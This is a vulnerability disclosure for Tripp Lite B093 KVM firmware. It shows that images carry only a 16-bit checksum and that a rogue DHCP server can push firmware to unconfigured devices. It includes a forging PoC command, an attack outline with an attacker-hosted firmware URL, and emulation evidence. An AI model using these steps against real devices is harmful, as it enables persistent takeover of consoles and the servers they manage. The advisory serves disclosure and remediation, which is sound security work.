# Tripp Lite B093 KVM Console 4.12.3 — firmware images are accepted with only a 16-bit additive checksum (no signature), and a rogue DHCP server can push them to unconfigured devices

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-345 Insufficient Verification of Data Authenticity (no signature exists, so CWE-347 does not strictly apply) |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (rogue DHCP responder vs. an unconfigured device). Authenticated web upload: 7.2 `AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `b093-series-firmware-v4123.zip` → `FW-2A45_B093_Series_FW_REV_D/b093-4.12.3.flash` (19,373,699 bytes; `/etc/version` = `TrippLite/B093 Version 4.12.3 a5834656`) |
| SHA-256 | ZIP `102a63915aadd68a23cc3a60f3a3c1dab563ff2b0c43d60da654518ab76f181e`; `.flash` `81114b412e05a9a5564e776f9c027139c330a9ac955d6cbd2829d52d4dd461ec` |
| Vendor | Tripp Lite (Eaton); the firmware is Opengear-derived (ACM700x platform: Marvell Armada-370, ARMv7 hard-float, uClibc 0.9.33.2) |
| Firmware ID | B09-12 |
| Report date | 2026-12-29 |

## Summary

Every firmware update path of the Tripp Lite B093 (firmware 4.12.3) ends in the vendor flasher
`/bin/netflash` (v2.2.0). Before erasing and programming the flash region, netflash verifies the image
with nothing but a **16-bit additive checksum stored in the last two bytes of the image**, followed by
plaintext `vendor`/`product`/`version` strings that are only compared as text. There is no key, hash or
signature in the image, and netflash does not even link a crypto library. Anyone can therefore modify an
image and recompute the two checksum bytes. On a device that is not yet configured (factory-fresh or after a
factory reset) this becomes a **pre-authentication remote** problem: the boot-time zero-touch provisioning
(`ztp.script`) takes a firmware URL from **DHCP option 43 sub-option 2**, downloads it with `curl --insecure`
and pipes it into `netflash -ZkiE`, so any rogue DHCP responder on the same broadcast domain can install
attacker-controlled firmware. Running the unmodified vendor flasher under QEMU confirmed that a forged
image passes the check and is handed to the programming routine.

## Vulnerability Details

**Image format.** `b093-4.12.3.flash` = 8-byte header (LE `0x28cd3d45`, LE rootfs length `0x01066000`),
SquashFS 4.0/xz rootfs at 0x8, ARM zImage at 0x1066000, device tree at 0x1276e50, then a plaintext trailer:

```
0x1279e6a: "4.12.3\0TrippLite\0B093\0" 00 58 a5     <- version, vendor, product, 16-bit checksum (BE)
```

**The only integrity check (`/bin/netflash`, sha256 `3b28c8ab…247b0`, ARMv7 EABI5, NEEDED libz/libcrypt/libdl/libc).**
The routine at vaddr `0x13798` (file offset 0xb798) seeks to the end of the image, reads the last 4 bytes,
folds the running byte sum of the whole image to 16 bits and compares it with the big-endian trailer value
(`0x58a5` for the official image, reproduced with a Python sum). A mismatch prints
`netflash: bad image checksum=0x%04x, expected checksum=0x%04x` (file offset 0xf858) and exits with 25.
The call at `0xae7c-0xae88` is skipped entirely when `-n` ("file with no checksum at end") is given.

![image](image/1.png)

**Plaintext version block.** After the checksum, netflash compares the trailer strings: a different product
exits 10, a different vendor 11, the same version 12, an older version 13. `-i` ("ignore any version
information") skips all of this, and the system's own provisioning scripts pass `-i` (below). `-r` selects
any flash region (`/dev/flash/boot` = mtd0 is accepted for the bootloader, ` -np -r /dev/flash/boot`, file
offset 0x10433). No signature or public key exists anywhere in the rootfs; `/bin/flashw` writes flash
without any check at all (per the batch analysis; not re-verified here).

**Unauthenticated trigger (network).** On every DHCP lease the hook `/etc/scripts/udhcpc.d/500-ztp`
(lines 3-9, 25-31) starts `ztp.script` when the device is *unconfigured* (`config.interfaces.wan.mode` and
`config.lhvpn` both empty) and DHCP carried option 43 (`vendorspec_*`, pushed by `udhcpc.d/100-infod`
lines 54-59). `ztp.script` handles sub-option 2 as a firmware URL list:

![image](image/2.png)

`backup-url loadimage` then runs the vendor pipeline. TLS verification is off by default (`secure_download`,
lines 101-113: `curl … $([ $secure ] || echo " --insecure")`; `$secure` is only set when a USB stick with
`ca-bundle.crt` plus a client certificate is attached), the letters-only guard on a `;nf=` URL suffix
allows `-n`/`-F`/`-H`, `-i` is hard-coded (downgrades accepted), and netflash reads the image from stdin:

![image](image/3.png)

**Other entry points.** Web UI: `netflash.cgi` (sha256 `e7133e9e…1922`) checks the session
("Invalid Session, please log in first", file offset 0x6729) and then `execl("/bin/netflash",
"netflash", "cgi://flashfile,flashopts,", 0)` (offsets 0x6b6a/0x6b78) — an administrator, or anyone who
obtains a session, can upload any image whose two checksum bytes fit. USB: `/etc/rc` line 328-329 runs
`/etc/scripts/load-manifest` at boot; a `manifest.og` on a USB mass-storage device can set `image=`,
`flash_force` (flash without any check), `nf=` (netflash option string) and `script=` (root shell script) —
by design for the installer, but equally usable by anyone with physical access.

## Proof of Concept

`poc/forge_image.py` builds a forged image from the official `.flash`: it overwrites 4 bytes of the
SquashFS superblock at 0x1c (`04 00 11 00` → `de ad be ef`), the 14-byte device-tree model string
`TrippLite B093` → `ATTACKER-IMG-1` at 0x1276ebc and the version `4.12.3` → `9.99.9`, then rewrites the
last two bytes with the new 16-bit sum (`0x58a5` → `0x5afe`); 24 bytes differ in total. `--no-fix` leaves
the checksum untouched (control image).

```sh
python3 poc/forge_image.py b093-4.12.3.flash evil_9.99.9.flash \
    --set 0x1276ebc=41545441434b45522d494d472d31 --set 0x1c=deadbeef --version 9.99.9
# 24 bytes differ from the vendor image; sha256 7630293e…e63dc
```

On a real unconfigured device the end-to-end attack is: answer the device's DHCP request with a lease and
option 43 sub-option 2 = `http://<attacker>/evil.flash`; `ztp.script` → `backup-url loadimage` →
`curl --insecure … | netflash -ZkiE -- -` flashes it and the device reboots with the attacker's firmware.
This DHCP step was **not** executed in the lab (see below); the flasher step was, with the same command line.

## Emulation Verification

**Level 1 — full-system boot (existing `emulation_evidence/`, re-verified: all 119 files match `SHA256SUMS`).**
The vendor rootfs was booted as an initramfs on `qemu-system-arm -M virt -cpu cortex-a15 -m 768M` with a
generic kernel (`vmlinuz-6.1.0-50-armmp`; the Armada-370 board is not emulated) and the vendor `/bin/init` as
PID 1. Cherokee 1.2.101 listened on 80/443 and `GET /cgi-bin/index.cgi` returned the
`TrippLite Management Console` login page (`commands.sh`, `qemu-command.txt`, `run.json`, `http-index.raw`).
Only unauthenticated GETs were sent: the web upload needs a session and the emulated machine has no MTD
device (`No flash config support`), so the flasher was exercised at Level 2.

![image](image/5_emulation.png)

**Level 2 — the unmodified vendor flasher under `qemu-arm` 10.2.1 (done for this report, `poc/emu/`).**

```sh
bash poc/emu/run_netflash_poc.sh <extracted rootfs> b093-4.12.3.flash <scratch dir>   # log: poc/emu/netflash_poc.log
#   poc/emu/patch_netflash_jail.py : scratch copy of /bin/netflash, only the 10-byte DT_NEEDED string
#                                    "libdl.so.0" -> "/mnt/mf.so" differs (code untouched; sha256 7d0aa720…)
#   clang -target armv7-linux-gnueabihf -nostdlib -shared -fPIC -fuse-ld=lld -Wl,--hash-style=sysv \
#         -o mf.so poc/emu/mtdfake.c <rootfs>/lib/libdl.so.0        # fake /dev/flash/image = 32 MiB file
#   poc/emu/nf_jail.sh <rootfs> <scratch> -- -t -k img/evil_9.99.9.flash
#     = python3 pty_run.py bwrap --unshare-pid --ro-bind <rootfs> / --dev /dev \
#            --ro-bind /usr/bin/qemu-arm /dev/shm/qemu-arm --bind <scratch> /mnt --chdir /mnt \
#            --setenv PATH /nonexistent -- /dev/shm/qemu-arm /mnt/netflash -t -k img/evil_9.99.9.flash
```

The fake flash holds the official 4.12.3 image, so netflash sees a device running 4.12.3. `-t` = "check the
image and then throw it away", `-k` = do not kill other processes. Observed (2026-12-29 01:03 UTC):

![image](image/4_emulation.png)

| Claim (static) | Observed with the vendor binary |
|---|---|
| Only a 16-bit sum protects the image | `evil_9.99.9.flash` (24 bytes changed, sum recomputed): `the image file is good; no more to do (-t)`, exit 0 |
| The sum is the only check on content | Same edits without fixing the sum: `bad image checksum=0x5afe, expected checksum=0x58a5`, exit 25 |
| `-n` switches the check off | `-n` + bad-sum image: good, exit 0 |
| Version strings are plain text | older `4.12.2` → exit 13; with `-i` → good, exit 0; same version → exit 12; wrong vendor 11, wrong product 10 |
| `backup-url` pipeline accepts it | `netflash -t -ZkiE -- -` with the forged image on stdin: `image is not already in flash`, good, exit 0 |
| Image reaches the flash programming | exact vendor command line `netflash -ZkiE -- -`: `programming FLASH device /dev/flash/image`; exit 34 only because the fake MTD refuses `MEMERASE` (fake flash left unchanged) |

Not verified in emulation: the DHCP/`ztp.script`/`curl` part (needs a DHCP server and a writable flash in the
guest), the CGI multipart path of `netflash.cgi` and its session check, `flashw`, and a reboot with the
forged image. The forged image demonstrates the verification gap; it was not built to boot.

## Impact

An attacker on the same broadcast domain as an unconfigured B093 (typical for a device straight out of the
box) can replace its firmware without any credential: full control of the KVM console, its serial ports and
connected servers, persistent backdoor, and credentials/configuration of the managed devices. An
administrator session, or physical USB access, gives the same result. Because `-i` is hard-coded in the
provisioning path, outdated vulnerable releases can also be reinstalled.

## Suggested Remediation

1. Sign firmware images (e.g. Ed25519/RSA-PSS over a digest of the image) with an offline vendor key, embed
   the public key in the bootloader and in `netflash`, and refuse to erase flash unless the signature
   verifies; keep the 16-bit sum only as a corruption check.
2. Do not take firmware URLs from unauthenticated DHCP options: require HTTPS with certificate validation
   (remove the default `--insecure`) and pin the vendor CA, or disable zero-touch firmware until an
   administrator opts in.
3. Remove `-n`/`-i`/`-r`/`flash_force`/`script=` options from unauthenticated or physically exposed paths,
   and enforce an anti-rollback counter in the bootloader.

## Verification notes

Re-verified against the real files (rootfs re-extracted from the `.flash` in the ZIP; read-only):

* `bin/netflash` (70,756 B), `home/httpd/cgi-bin/netflash.cgi` (32,868 B), `etc/scripts/ztp.script`,
  `etc/scripts/backup-url`, `etc/scripts/udhcpc.d/{100-infod,500-ztp}`, `etc/scripts/load-manifest`,
  `etc/rc`, `etc/rc.dev` exist with the content cited above; the checksum routine, its single guarded
  call site (0xae7c-0xae88) and all quoted strings/offsets were re-derived from the binary and re-checked
  dynamically.
* Corrections to the batch report (`analysis_batch_09/runs/B09-12/report.md`): netflash is **v2.2.0**
  (`netflash -v`; the report quotes an unrelated string `1.2.3`). Cherokee is in **`/sbin/`**
  (`/sbin/cherokee`, `/sbin/cherokee-worker`, started from `/etc/inittab`), not `/bin/`. An **older**
  image makes netflash exit **13**; exit 12 means "same version" — so `load-manifest` (lines 62-81) only
  falls through for the same version and rejects an older image ("failed check") unless `flash_force` is
  set; downgrade is nonetheless possible through `backup-url loadimage`, which hard-codes `-i` (shown
  above: `4.12.2` accepted with `-i`). The trailing bytes `58 a5` are the checksum value itself
  (big-endian `0x58a5`), not a separate "magic".
* The vendor `netflash` kills processes listed in `/etc/netflash_kill_list.txt` before flashing. In the lab
  it ran in a PID namespace without `/proc`, read-only rootfs and an empty `PATH`; the CGI-mode attempts
  made during setup were dropped from the PoC for that reason.

## References

- Firmware URL: https://assets.tripplite.com/firmware/b093-series-firmware-v4123.zip
- Firmware ID: B09-12
- Lab evidence: `emulation_evidence/` (full-system boot), `poc/emu/netflash_poc.log` (flasher run), `poc/make_shots.py`
